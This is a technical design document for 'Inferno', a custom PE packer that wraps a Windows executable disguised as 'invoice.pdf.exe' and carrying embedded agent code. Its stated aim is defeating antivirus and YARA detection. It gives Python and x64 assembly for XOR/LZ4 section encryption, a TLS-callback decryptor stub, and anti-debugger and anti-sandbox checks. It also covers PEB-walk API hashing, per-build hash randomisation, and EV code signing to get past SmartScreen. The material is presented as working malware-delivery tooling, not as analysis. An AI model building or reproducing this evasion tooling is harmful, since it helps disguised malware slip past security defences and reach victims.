# Inferno Custom PE Packer (Phase 3)

## Why It Exists

Static AV engines and YARA rules detect malware by scanning file contents for known byte signatures — specific sequences in `.text`, `.rdata`, or `.data` sections that match a threat signature. The Inferno wrapper (`invoice.pdf.exe` on Windows) is a compiled C++ binary that carries embedded agent code. Without packing, any AV vendor could signature its import table, string pool, or code patterns.

The packer solves this by **obfuscating the binary at rest**:

- Sections are **LZ4-compressed** then **XOR-encrypted** on disk
- A tiny **TLS callback decryptor stub** is injected into the PE
- The stub runs **before `main()`** — during process attach, before any code executes — and transparently decrypts + decompresses the original sections in memory
- The decryption key is **per-build random**, so every build produces a unique binary hash
- The binary's hash is further randomized with **low-entropy padding**

The result: every compiled wrapper is byte-unique, defeating static signatures without changing the program's runtime behavior.

---

## Architecture Overview

### Build Pipeline (Windows only)

```text
source.cpp  ──→  linker  ──→  invoice.pdf.exe (plain PE)
                                   │
                          packer.py (POST_BUILD)
                                   │
                                   ▼
                          invoice.pdf.exe (packed PE)
                                   │
                          signtool (optional POST_BUILD)
                                   │
                                   ▼
                          signed + packed PE
```

The packer runs as a **CMake POST_BUILD** step, meaning it always operates on the fully-linked PE. It writes to a `.packed` temp file then atomically renames, so a crash during packing never corrupts the original binary.

### Packing Pipeline (inside packer.py)

```text
                  ┌─────────────────────┐
                  │     Parse PE        │
                  │  (sections, dirs,   │
                  │   relocs, imports)  │
                  └────────┬────────────┘
                           ▼
                  ┌─────────────────────┐
                  │  Collect sections   │──── skip .bss, uninit,
                  │  to pack            │     loader-critical dirs
                  └────────┬────────────┘
                           ▼
                  ┌─────────────────────┐
                  │  LZ4 compress +     │
                  │  XOR encrypt each   │
                  │  section            │
                  └────────┬────────────┘
                           ▼
                  ┌─────────────────────┐
                  │  Split .reloc       │──── minimal (loader) +
                  │                     │     saved (stub applies)
                  └────────┬────────────┘
                           ▼
                  ┌─────────────────────┐
                  │  Build stub blob    │──── header + code +
                  │                     │     descs + saved relocs
                  └────────┬────────────┘
                           ▼
                  ┌─────────────────────┐
                  │  Inject stub into   │──── extend last section,
                  │  PE + TLS callback  │     write TLS directory
                  └────────┬────────────┘
                           ▼
                  ┌─────────────────────┐
                  │  Overwrite section  │
                  │  data with packed   │
                  │  bytes              │
                  └────────┬────────────┘
                           ▼
                  ┌─────────────────────┐
                  │  Null checksum,     │
                  │  add random padding │
                  └────────┬────────────┘
                           ▼
                  ┌─────────────────────┐
                  │  Atomic rename      │
                  │  .packed → .exe     │
                  └─────────────────────┘
```

---

## Component Breakdown

### 1. PE Parser (`packer.py` — `PEFile` class)

Full-featured PE parser supporting both PE32 and PE32+, reading DOS header, COFF file header, optional header, section table, and data directories. Key design decisions:

- **Validates bounds on every read** — corrupt or malicious PEs fail early with a clear error (`_check_bounds`)
- **Section count sanity check** — rejects PEs claiming >100 sections as likely corrupt
- **Alignment validation** — rejects zero alignment values (which would cause division-by-zero downstream)

```python
class PEFile:
    def _parse(self):
        # Read DOS header, validate MZ magic
        # Read e_lfanew, validate PE\0\0 signature
        # Parse COFF header (machine, num_sections, ...)
        # Parse optional header (PE32 or PE32+)
        # Parse section table into IMAGE_SECTION_HEADER list
        # Read raw section data
```

### 2. Section Collection (`collect_descriptors`)

Not every section should be packed. The packer skips:

- **`.bss`** — uninitialized data (has no raw bytes on disk)
- **Sections with `IMAGE_SCN_CNT_UNINITIALIZED_DATA`** — same reason
- **Zero-length sections** — nothing to pack
- **Sections containing loader-critical data directories** — specifically `IMAGE_DIRECTORY_ENTRY_IMPORT` (index 1) and `IMAGE_DIRECTORY_ENTRY_BASERELOC` (index 5). The Windows loader must read imports and apply relocations **before** TLS callbacks execute; encrypting these sections would crash the process before the stub can decrypt

```python
LOADER_CRITICAL_DIRS = (1, 5)  # IMPORT, BASERELOC

def collect_descriptors(pe):
    for sec, raw in zip(pe.sections, pe.section_raw):
        if not should_pack(sec, raw): continue
        if any(pe.section_contains_data_dir(sec, idx)
               for idx in LOADER_CRITICAL_DIRS):
            continue
        descs.append(SectionDesc(sec, raw))
```

### 3. Compression + Encryption (`pack_sections`)

Each section is independently LZ4-compressed then XOR-encrypted:

```python
def pack_sections(descs, key, no_compress=False):
    for d in descs:
        raw = d.raw_data
        if not no_compress:
            pre_encrypt, was_compressed = compress_lz4(raw)
        encrypted = rolling_xor(pre_encrypt, key)
        if len(encrypted) <= d.size_of_raw_data:
            d.packed_data = encrypted
```

**XOR scheme** (`rolling_xor`): `output[i] = data[i] ^ key[i % key_len] ^ (i & 0xFF)`. This is a rolling XOR with positional mixing — the same plaintext at different offsets produces different ciphertext, preventing known-plaintext attacks on repeated data.

**Size constraint**: If the encrypted (compressed) data exceeds the section's original raw data size on disk, the section is left unpacked. The compressed data must fit in the same file slot.

**64 KiB limit**: The stack-based LZ4 decompression buffer in the stub is limited to 64 KiB. Sections larger than this that were actually compressed are skipped with a warning — they would decompress beyond the buffer and corrupt the stack. (Future work: resolve `VirtualAlloc` for arbitrarily large sections.)

### 4. ASLR-Safe Relocation Handling (`process_relocs`)

**The Problem**: If we simply encrypt sections and leave the `.reloc` table intact, the Windows loader will apply base relocations **to ciphertext** during process startup. XOR and addition do not commute — applying `+= delta` to encrypted bytes and then decrypting produces garbage. We cannot decrypt first (code is still encrypted) nor relocate first (relocating ciphertext is wrong).

**The Solution**: Split the `.reloc` table into two parts:

1. **Minimal table** — entries for **non-encrypted sections only** (imports, stub section, etc.). Written to the PE's `.reloc` data directory so the loader applies fixups to unencrypted regions at load time normally.

2. **Saved reloc data** — entries for **encrypted sections only**. Embedded in the stub blob as a flat array. The stub applies these **after XOR decryption**, producing correct (plaintext `+ delta`) fixups.

```python
def process_relocs(pe, encrypted_rvas):
    # Parse all .reloc blocks
    for each entry:
        if full_rva is in encrypted_rvas:
            saved_entries.append(entry)
        else:
            non_encrypted_entries.append(entry)

    # Build minimal .reloc (non-encrypted only)
    minimal = build_reloc_table(non_encrypted_entries)

    # Build flat saved format: [DWORD count][{ rva, type_ofs }×N]
    saved = pack_flat_format(saved_entries)

    return minimal, saved
```

**Result**: ASLR is preserved (`DYNAMIC_BASE` is NOT cleared). The loader loads the image at a random base, applies fixups to imports and the stub itself, but never touches encrypted regions. The stub applies the full original fixups post-decryption.

### 5. Stub Blob (`build_stub` + `stub.asm`)

The stub blob is laid out as:

```
┌──────────────────────────────┐
│  Header (64 bytes)           │
│  ┌─ magic: 'PACK'           │
│  ├─ key_size: 32            │
│  ├─ xor_key[32]             │
│  ├─ preferred_base          │
│  ├─ num_sections            │
│  ├─ descs_offset            │
│  ├─ reloc_offset            │
│  └─ reloc_size              │
├──────────────────────────────┤
│  Code (NASM stub.bin)       │
│  ┌─ anti-debug checks      │
│  ├─ PEB-walk API resolver  │
│  ├─ XOR decrypt loop       │
│  ├─ LZ4 decompress         │
│  └─ relocation apply       │
├──────────────────────────────┤
│  Section Descriptors        │
│  ┌─ RVA (8 bytes)          │
│  ├─ compressed_sz (4)      │
│  └─ decompressed_sz (4)    │
│  ... (N × 16 bytes)         │
├──────────────────────────────┤
│  Saved Reloc Data (flat)    │
│  ┌─ count (DWORD)           │
│  ├─ rva (DWORD)            │
│  ├─ type_ofs (WORD)        │
│  ... (count × 6 bytes)      │
└──────────────────────────────┘
```

#### Header structure (`packer.py` `build_stub`)

```python
header = struct.pack("<II32sQIIII",
    STUB_MAGIC,           # 'PACK' = 0x4B434150
    len(key),             # 32 (256-bit key)
    key.ljust(32, b'\x00'), # XOR key
    preferred_base,       # Original ImageBase for reloc delta
    num_sections,         # Section count
    descs_offset,         # Offset from header to section descriptors
    reloc_offset,         # Offset from header to saved reloc data
    reloc_size)           # Size of saved reloc data
```

#### NASM Stub (`stub.asm`) — Execution Flow

The stub runs as a **TLS callback** — Windows calls it during process attach, before `main()`. Signature: `void NTAPI TlsCallback(PVOID DllHandle, ULONG Reason, PVOID Reserved)`.

**Step 1 — Anti-debug checks:**

```asm
; PEB BeingDebugged
mov     rax, gs:[0x60]       ; rax = PEB
cmp     byte [rax + 2], 0    ; PEB->BeingDebugged
jne     .early_return        ; exit silently under debugger

; PEB NtGlobalFlag
mov     eax, [r15 + 0x68]    ; PEB->NtGlobalFlag
and     eax, 0x70            ; check FLG_HEAP_ENABLE_TAIL_CHECK |
                             ; FLG_HEAP_ENABLE_FREE_CHECK |
                             ; FLG_HEAP_VALIDATE_PARAMETERS
jne     .early_return

; rdtsc timing check (detect emulation/sandboxing)
rdtsc                        ; start timestamp
; ... busy loop ...
rdtsc                        ; end timestamp
sub     eax, r12d            ; delta
cmp     eax, 50000           ; too slow → likely sandbox
jg      .early_return
```

**Step 2 — API resolution via PEB-walk + ROR-13 hash:**

The stub cannot import any functions (the import table is processed by the loader from the unencrypted original, but calling imported functions would require the stub to know their addresses). Instead, it walks the PEB's `InMemoryOrderModuleList`, parses each module's export table, and finds `VirtualProtect` by computing the **ROR-13 hash** of each export name:

```asm
; Walk PEB → Ldr → InMemoryOrderModuleList
mov     rbx, [r12 + 0x18]    ; PEB->Ldr
mov     rbx, [rbx + 0x20]    ; Ldr->InMemoryOrderModuleList.Flink

; For each module:
;   Validate DOS/PE headers
;   Parse IMAGE_EXPORT_DIRECTORY
;   Walk export name pointer table
;   Compute ROR-13 hash of each name
.hash_loop:
    ror     eax, 13
    add     eax, ecx          ; hash = ROR-13(hash) + c
;   Compare against VIRTUAL_PROTECT_HASH (0x7946C61B)
;   On match: resolve address from AddressOfFunctions[ordinal]
```

**Step 3 — XOR decryption:**

```asm
.xor_loop:
    ; rolling_xor: data[i] ^= key[i % key_size] ^ (i & 0xFF)
    xor     edx, edx
    mov     eax, edi
    div     ecx               ; edx = i % key_size
    movzx   esi, byte [r13 + StubHeader.xor_key + rdx]
    xor     esi, edi
    and     esi, 0xFF
    xor     byte [r14 + rdi], sil
    inc     edi
    cmp     edi, r8d
    jb      .xor_loop
```

**Step 4 — LZ4 decompression:**

The stub contains a **from-scratch LZ4 block decompressor** (no external dependencies). It handles the standard LZ4 block format:

- Reads a token byte: high nibble = literal length, low nibble = match length (minus 4)
- Copy literals directly
- Copy back-referenced match data byte-by-byte (supports overlapping matches)
- Full bounds checking on every read/write

```asm
lz4_decompress:
    ; Parameters: rcx=src, edx=src_size, r8=dst, r9d=dst_size
    ; Returns: eax=bytes written (0 on error)
    ; Full bounds-checked implementation
```

**Step 5 — Apply base relocations:**

After all sections are decrypted, the stub walks the embedded saved reloc data and applies `IMAGE_REL_BASED_DIR64` fixups:

```asm
; For each saved entry:
;   target = actual_base + entry.rva
;   *(uint64_t*)target += preferred_base - actual_base
add     qword [rdi], r14
```

This step only runs if the actual load address differs from `preferred_base` (delta ≠ 0), which is the normal case when ASLR is active.

### 6. TLS Callback Injection (`inject_stub`)

The stub blob is injected by **extending the last section** in both raw and virtual size:

1. **Section extension**: The last section's `SizeOfRawData` and `VirtualSize` are increased to accommodate the stub. Characteristics gain `EXECUTE | READ`.

2. **Stub placement**: Written at the end of the last section's raw data. Its RVA is computed from the section's start.

3. **TLS directory**: A new `IMAGE_DATA_DIRECTORY_ENTRY_TLS` is created pointing to a TLS directory structure and callback array:

```python
# TLS directory structure (PE32+)
tls_dir = struct.pack("<QQQQII",
    stub_va, stub_end_va,     # StartAddressOfRawData, EndAddressOfRawData
    0,                        # AddressOfIndex
    callback_va,              # AddressOfCallBacks
    0, 0)                     # SizeOfZeroFill, Characteristics
```

4. **Callback array**: A null-terminated array of function pointers, with the first entry pointing to the stub code (right after the 64-byte header):

```python
callback_list = struct.pack("<QQ", code_va, 0)
```

5. **`.reloc` replacement**: The original `.reloc` data directory is updated to point to the minimal table (non-encrypted entries only). The original reloc data is overwritten in-place.

6. **SizeOfImage update**: The PE's `SizeOfImage` is updated to account for the extended last section.

### 7. Binary Finalization

- **Checksum zeroed**: The PE checksum becomes invalid after modifications, so it's set to 0 (Windows tolerates this).
- **Random padding**: 0–4080 bytes of `0xAB` filler appended to the end of the file. This changes the file hash without affecting functionality.
- **Atomic write**: Output is written to a `.packed` temp file with `fsync()`, then atomically renamed to the final path. A crash during writing never corrupts the original input.

---

## CMake Integration

From `wrapper/CMakeLists.txt` (Windows-only block):

```cmake
# ── 1. Assemble stub.bin (or use pre-compiled) ─────────
find_program(NASM nasm)
if(NASM_FOUND)
    add_custom_command(
        OUTPUT  ${STUB_BIN}
        COMMAND ${NASM} -f bin -O0 -o "${STUB_BIN}" "packer/stub.asm"
        DEPENDS "packer/stub.asm"
        COMMENT "Assembling packer decryptor stub (stub.asm → stub.bin)")
else()
    set(STUB_BIN "${CMAKE_SOURCE_DIR}/packer/stub.bin")
endif()

# ── 2. Per-build random XOR key ─────────────────────────
string(RANDOM LENGTH 32 ALPHABET "0123456789abcdef" INFERNO_PACKER_KEY)

# ── 3. POST_BUILD packer step ──────────────────────────
add_custom_command(TARGET inferno_wrapper POST_BUILD
    COMMAND ${Python3_EXECUTABLE} "packer.py"
            "--input" "$<TARGET_FILE:inferno_wrapper>"
            "--output" "$<TARGET_FILE:inferno_wrapper>.packed"
            "--key" "${INFERNO_PACKER_KEY}"
            "--verbose"
    COMMAND ${CMAKE_COMMAND} -E rename
            "$<TARGET_FILE:inferno_wrapper>.packed"
            "$<TARGET_FILE:inferno_wrapper>"
    COMMENT "Packing inferno_wrapper (XOR+LZ4+TLS, key=${INFERNO_PACKER_KEY})")
```

Key design choices:
- **Per-build key**: Every CMake invocation generates a fresh 32-byte hex key via `string(RANDOM)`. This guarantees a unique packed binary every build.
- **`--quick` flag**: CI/sandbox environments can set `-DINFERNO_PACKER_QUICK=ON` to skip anti-debug rdtsc checks (which can false-positive in virtualized CI runners).
- **Code signing optional**: Controlled by `-DINFERNO_CODE_SIGN=ON`. Runs after packing so the final packed PE is signed.

---

## Security Model

### What It Protects Against

| Threat | Protection |
|--------|-----------|
| Static AV signature matching | Per-build unique XOR key + random padding → every build has a different hash |
| YARA byte-pattern rules | Sections are LZ4-compressed + XOR-encrypted at rest; original byte patterns never appear on disk |
| Emulation/sandbox analysis | rdtsc timing check detects slow execution environments |
| Debugger analysis | PEB `BeingDebugged` and `NtGlobalFlag` checks cause early exit |
| Import table scanning | Imports are NOT encrypted (loader needs them), but their addresses in `.text` are encrypted |
| Reproducible builds | Random key + padding ensures no two builds are identical |

### What It Does NOT Protect Against

| Area | Rationale |
|------|-----------|
| Runtime behavior analysis | The sections are fully decrypted in memory before `main()` runs. Once running, the binary behaves identically to the original. |
| Memory scanning after decryption | A scanner that suspends the process after TLS callbacks run will see plaintext sections. |
| Import table | The import directory is not encrypted because the loader must resolve imports before TLS callbacks execute. An import scanner can list all DLLs and functions. |
| Entropy analysis | The XOR-encrypted sections have high entropy, which is a heuristic signal for some AV engines. LZ4 compression reduces entropy somewhat. |
| Stack or heap canaries | No protection against runtime hooking or API monitoring. |

### Code Signing

For production use, the packed binary can be digitally signed with an EV certificate via the `INFERNO_CODE_SIGN=ON` CMake option. This bypasses Windows SmartScreen at first execution. The PFX password is read from the `INFERNO_CERT_PASSWORD` environment variable only — never from CMake cache or build logs.

---

## Files

| File | Purpose |
|------|---------|
| `packer/packer.py` | Main packing pipeline: PE parser, compress/encrypt, stub builder, TLS injector |
| `packer/stub.asm` | NASM x64 TLS callback decryptor stub (production — position-independent, full anti-debug) |
| `packer/stub.c` | C reference implementation of the TLS callback (compiled with clang + objcopy for alternative `stub.bin`) |
| `packer/stub.bin` | Pre-compiled stub binary (fallback when NASM is not available) |

### Build Order

```bash
# Assemble the stub
nasm -f bin -O0 -o packer/stub.bin packer/stub.asm

# Or compile from C (alternative)
clang -c -nostdlib -fPIC -Os -m64 packer/stub.c -o stub.o
objcopy -O binary -j .text stub.o packer/stub.bin

# Run the packer manually
python3 packer/packer.py --input input.exe --output packed.exe --key AABBCCDD00112233 --verbose
```
